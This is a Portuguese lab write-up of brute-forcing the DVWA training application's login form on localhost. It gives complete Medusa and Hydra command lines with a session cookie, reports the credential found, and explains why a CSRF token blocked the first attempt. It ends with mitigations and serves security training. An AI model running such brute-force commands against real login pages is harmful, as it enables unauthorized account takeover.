# Teste de Força Bruta — Formulário Web (DVWA)

## Objetivo
Automatizar tentativas de login na aplicação DVWA (Damn Vulnerable Web Application), 
nível de segurança **low**, utilizando Medusa e Hydra.

## Tentativa 1 — login.php (não teve sucesso)

Tentei aplicar força bruta diretamente na página principal de login (`login.php`), 
mas o ataque não funcionou. O motivo é que o DVWA utiliza um **token CSRF** 
(`user_token`) nesse formulário, que muda a cada carregamento da página e é 
validado pelo servidor. Como o Medusa/Hydra reenviam sempre o mesmo payload, o 
token se torna inválido antes mesmo da checagem de usuário/senha, fazendo o 
ataque falhar.

## Tentativa 2 — seção Brute Force (sucesso)

A seção `/vulnerabilities/brute/` do DVWA não possui proteção de token CSRF, 
sendo o cenário correto para esse tipo de teste.

### Wordlist utilizada

**users.txt** e **pass2.txt**

### Comando Medusa executado

medusa -h 127.0.0.1 -n 42001 -U users.txt -P pass2.txt -M web-form
-m FORM:"/vulnerabilities/brute/"
-m FORM-DATA:"get?username=&password=&Login=Login"
-m DENY-SIGNAL:"Username and/or password incorrect."
-m CUSTOM-HEADER:"Cookie: PHPSESSID=11a45a9f490f1fa87a6e42950030d0c8; security=low"

### Comando Hydra executado (comparação)

hydra -L users.txt -P pass2.txt 127.0.0.1 -s 42001 http-get-form
"/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie: PHPSESSID=11a45a9f490f1fa87a6e42950030d0c8; security=low:F=Username and/or password incorrect."

### Resultado

Ambas as ferramentas confirmaram a combinação válida: **`admin:admin`**

## Comparação Medusa x Hydra

O Medusa exige a configuração explícita de múltiplos módulos (`FORM`, `FORM-DATA`, 
`DENY-SIGNAL`, `CUSTOM-HEADER`), tornando o comando mais extenso. O Hydra, por sua 
vez, condensa toda a lógica de ataque a formulário web em uma única string 
separada por `:`, o que tornou o comando mais direto e rápido de montar nesse 
cenário específico.

## Mitigação recomendada

- Implementar token CSRF (ou equivalente) em **todos** os formulários de 
  autenticação, não apenas no login principal
- Limitar tentativas de login por IP/usuário (rate limiting)
- Implementar CAPTCHA após algumas tentativas falhas
- Elevar o nível de segurança da aplicação (medium/high/impossible) e observar 
  como as proteções adicionais dificultam o ataque
